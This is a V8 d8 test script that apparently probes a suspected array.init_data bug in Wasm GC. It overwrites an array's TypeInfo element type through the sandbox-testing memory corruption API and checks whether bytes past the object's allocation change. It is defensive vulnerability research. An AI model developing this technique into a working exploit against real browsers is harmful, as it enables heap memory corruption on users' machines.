// Isolated test-only diagnostic for the V8 Wasm GC array.init_data
// TypeInfo/physical-stride mismatch candidate.
// Requires d8 built with v8_enable_memory_corruption_api=true plus
// --sandbox-testing --allow-natives-syntax. This is NOT a normal-JS PoC.
// It does not scan heap objects or follow pointers: it snapshots/restores only
// the bytes immediately following one destination WasmArray allocation.

if (typeof Sandbox !== 'object' ||
    typeof Sandbox.corruptObjectField !== 'function' ||
    typeof Sandbox.MemoryView !== 'function') {
  throw new Error('requires isolated sandbox-testing d8 memory corruption API');
}

// Create the test-only view early so a sandbox failure is localized before
// module construction and tier-up.
const view = new DataView(new Sandbox.MemoryView(0, 0x100000000));
print('MARK view-created');

d8.file.execute('pocs/lib/wasm-module-builder.js');

const builder = new WasmModuleBuilder();
const $i8 = builder.addArray(kWasmI8, {mutability: true});
const $i64 = builder.addArray(kWasmI64, {mutability: true});
const data = Array.from({length: 512}, (_, i) => (0x41 + 29 * i) & 0xff);
const $data = builder.addPassiveDataSegment(data);

builder.addFunction('alloc_i8', makeSig([kWasmI32], [wasmRefType($i8)]))
    .addBody([kExprLocalGet, 0, kGCPrefix, kExprArrayNewDefault, $i8])
    .exportFunc();
builder.addFunction('alloc_i64', makeSig([kWasmI32], [wasmRefType($i64)]))
    .addBody([kExprLocalGet, 0, kGCPrefix, kExprArrayNewDefault, $i64])
    .exportFunc();

// array.init_data stack operands, bottom to top:
//   array, array_index, data_segment_offset, length
builder.addFunction(
    'init_i8',
    makeSig([wasmRefType($i8), kWasmI32, kWasmI32, kWasmI32], []))
    .addBody([
      kExprLocalGet, 0,
      kExprLocalGet, 1,
      kExprLocalGet, 2,
      kExprLocalGet, 3,
      kGCPrefix, kExprArrayInitData, $i8, $data,
    ])
    .exportFunc();
builder.addFunction('get_i8',
    makeSig([wasmRefType($i8), kWasmI32], [kWasmI32]))
    .addBody([
      kExprLocalGet, 0, kExprLocalGet, 1, kGCPrefix, kExprArrayGetU, $i8,
    ])
    .exportFunc();

const {alloc_i8, alloc_i64, init_i8, get_i8} = builder.instantiate().exports;
const dst = alloc_i8(64);
const wide = alloc_i64(1);

// Baseline: valid Wasm operation and input bytes.
%WasmTierUpFunction(init_i8);
init_i8(dst, 0, 0, 64);
if (get_i8(dst, 0) !== data[0] || get_i8(dst, 63) !== data[63]) {
  throw new Error('control init_data copy mismatch');
}
print('CONTROL_OK: valid i8 array.init_data length=64');

print('MARK before-address-and-metadata');
const addr = Sandbox.getAddressOf(dst);
print('MARK address=' + addr);
const size = Sandbox.getSizeOf(dst);
const map = view.getUint32(addr, true);
const typeInfo = view.getUint32(map + 0x14 - 1, true);
const oldElementType = view.getUint32(typeInfo + 0x8 - 1, true);
const wideMap = view.getUint32(Sandbox.getAddressOf(wide), true);
const wideTypeInfo = view.getUint32(wideMap + 0x14 - 1, true);
const i64ElementType = view.getUint32(wideTypeInfo + 0x8 - 1, true);
const strideByte = view.getUint8(map + 4);

// Discover the actual in-object character/data start using the known 64-byte
// control pattern; do not infer or follow any heap pointer.
let dataOffset = -1;
for (let off = 0; off + 64 <= size; off++) {
  let match = true;
  for (let i = 0; i < 64; i++) {
    if (view.getUint8(addr + off + i) !== data[i]) { match = false; break; }
  }
  if (match) { dataOffset = off; break; }
}
if (dataOffset < 0 || strideByte !== 1 || oldElementType === i64ElementType) {
  throw new Error('unexpected layout; refusing diagnostic mutation');
}

const SNAP = 512;
const before = new Uint8Array(SNAP);
const changedMask = new Uint8Array(SNAP);
for (let i = 0; i < SNAP; i++) before[i] = view.getUint8(addr + size + i);

// The only corruption is the test-only TypeInfo element-kind field. The Map's
// physical stride remains one byte. The source segment is 512 bytes, so the
// suspected i64-width read is in-bounds while the i8 destination allocation is
// only 64 payload bytes.
view.setUint32(typeInfo + 0x8 - 1, i64ElementType, true);
let operationReturned = false;
try {
  init_i8(dst, 0, 0, 64);
  operationReturned = true;
} finally {
  // Restore metadata before reading/restoring the single bounded destination
  // overrun window. No GC-triggering operations are intentionally performed.
  view.setUint32(typeInfo + 0x8 - 1, oldElementType, true);
}

let changed = 0;
let sourceTailMatches = 0;
for (let i = 0; i < SNAP; i++) {
  const now = view.getUint8(addr + size + i);
  if (now !== before[i]) {
    changed++;
    changedMask[i] = 1;
  }
  // If the helper copied eight bytes per i8 logical element, bytes after the
  // 64-code-unit payload should continue the known segment pattern. We report
  // only a count, never the bytes themselves.
  const sourceIndex = (size - dataOffset) + i;
  if (sourceIndex < data.length && now === data[sourceIndex]) sourceTailMatches++;
}
for (let i = 0; i < SNAP; i++) {
  if (changedMask[i]) view.setUint8(addr + size + i, before[i]);
}

const metadataRestored =
    view.getUint32(typeInfo + 0x8 - 1, true) === oldElementType;
const windowRestored = (() => {
  for (let i = 0; i < SNAP; i++) {
    if (view.getUint8(addr + size + i) !== before[i]) return false;
  }
  return true;
})();

print('DIAGNOSTIC version=' + version() +
      ' stride=' + strideByte + ' object_size=' + size +
      ' data_offset=' + dataOffset + ' operation_returned=' + operationReturned +
      ' changed_after_allocation=' + changed +
      ' source_pattern_matches=' + sourceTailMatches +
      ' metadata_restored=' + metadataRestored +
      ' snapshot_restored=' + windowRestored);
if (!metadataRestored || !windowRestored) {
  throw new Error('diagnostic cleanup failed; discard this isolate');
}
if (changed > 0) {
  print('OBSERVED_WRITE_PAST_OBJECT_ALLOCATION (test-only metadata mutation; not normal-JS reachability)');
} else {
  print('NO_OVERFLOW_OBSERVED');
}
